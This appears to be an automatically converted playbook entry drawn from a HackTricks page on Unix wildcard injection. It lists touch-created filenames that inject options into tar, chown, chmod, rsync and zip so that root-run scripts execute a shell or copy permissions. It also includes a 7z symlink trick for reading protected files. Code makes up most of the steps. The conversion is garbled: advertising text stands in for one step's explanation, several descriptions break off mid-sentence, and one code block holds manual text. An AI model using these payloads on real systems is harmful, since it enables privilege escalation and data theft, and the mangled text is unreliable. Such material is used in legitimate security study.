---
id: challenge-wildcards-spare-tricks-9e45d6
name: wildcards spare tricks
description: Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Team Expert)! Other ways to support HackTricks: If you want to see your company advertised in HackTricks or download HackTricks in PDF Check the SUBSCRIPTION PLANS! Get the official PEASS & HackTricks swag Discover The PEASS Family, our collection of exclusive NFTs Join the 💬 Discord group or the telegram group or follow us on Twitter 🐦 @carlospolopm. Share your hacking tricks by submitting PRs to the HackTricks and HackTricks Cloud github repos.
category: misc
triggers: [wildcards spare tricks, general, unknown, wildcards, spare, tricks]
tools: [file]
artifacts: [.txt, .zip]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: shishirsub10-hacktricks-10f75653b2b2
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# wildcards spare tricks

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-10f75653b2b2.json` (`TECH-24CD9258F187B756`)
**Source validation:** `imported`

## When to use

- wildcards spare tricks
- general
- Unknown

## Steps

### 1. chown, chmod

You can indicate which file owner and permissions you want to copy for the rest of the files You can exploit this using https://github.com/localh0t/wildpwn/blob/master/wildpwn.py _(combined attack)_\ More info in https://www.exploit-db.com/papers/33930

```bash
touch "--reference=/my/own/path/filename"
```

### 2. Tar

Execute arbitrary commands: You can exploit this using https://github.com/localh0t/wildpwn/blob/master/wildpwn.py _(tar attack)_\ More info in https://www.exploit-db.com/papers/33930

```bash
touch "--checkpoint=1"
touch "--checkpoint-action=exec=sh shell.sh"
```

### 3. Rsync

Execute arbitrary commands: You can exploit this using https://github.com/localh0t/wildpwn/blob/master/wildpwn.py _(_rsync _attack)_\ More info in https://www.exploit-db.com/papers/33930

```bash
Interesting rsync option from manual:

 -e, --rsh=COMMAND           specify the remote shell to use
     --rsync-path=PROGRAM    specify the rsync to run on remote machine
```

### 4. Rsync (command 2)

Execute arbitrary commands: You can exploit this using https://github.com/localh0t/wildpwn/blob/master/wildpwn.py _(_rsync _attack)_\ More info in https://www.exploit-db.com/papers/33930

```bash
touch "-e sh shell.sh"
```

### 5. 7z

In 7z even using -- before * (note that -- means that the following input cannot treated as parameters, so just file paths in this case) you can cause an arbitrary error to read a file, so if a command like the following one is being executed by root: And you can create files in the folder were this is being executed, you could create the file @root.txt and the file root.txt being a symlink to the file you want to read: Then, when 7z is execute, it will treat root.txt as a file containing the li

```bash
7za a /backup/$filename.zip -t7z -snl -p$pass -- *
```

**Expected:** showing the content.

### 6. 7z (command 2)

In 7z even using -- before * (note that -- means that the following input cannot treated as parameters, so just file paths in this case) you can cause an arbitrary error to read a file, so if a command like the following one is being executed by root: And you can create files in the folder were this is being executed, you could create the file @root.txt and the file root.txt being a symlink to the file you want to read: Then, when 7z is execute, it will treat root.txt as a file containing the li

```bash
cd /path/to/7z/acting/folder
touch @root.txt
ln -s /file/you/want/to/read root.txt
```

**Expected:** showing the content.

### 7. Zip

Execute arbitrary commands: Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Team Expert)! Other ways to support HackTricks: If you want to see your company advertised in HackTricks or download HackTricks in PDF Check the SUBSCRIPTION PLANS! Get the official PEASS & HackTricks swag Discover The PEASS Family, our collection of exclusive NFTs Join the 💬 Discord group or the telegram group or follow us on Twitter 🐦 @carlospolopm. Share your hacking tricks by submitting PRs to the

```bash
zip name.zip files -T --unzip-command "sh -c whoami"
```

## Placeholders to review

`COMMAND`, `PROGRAM`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
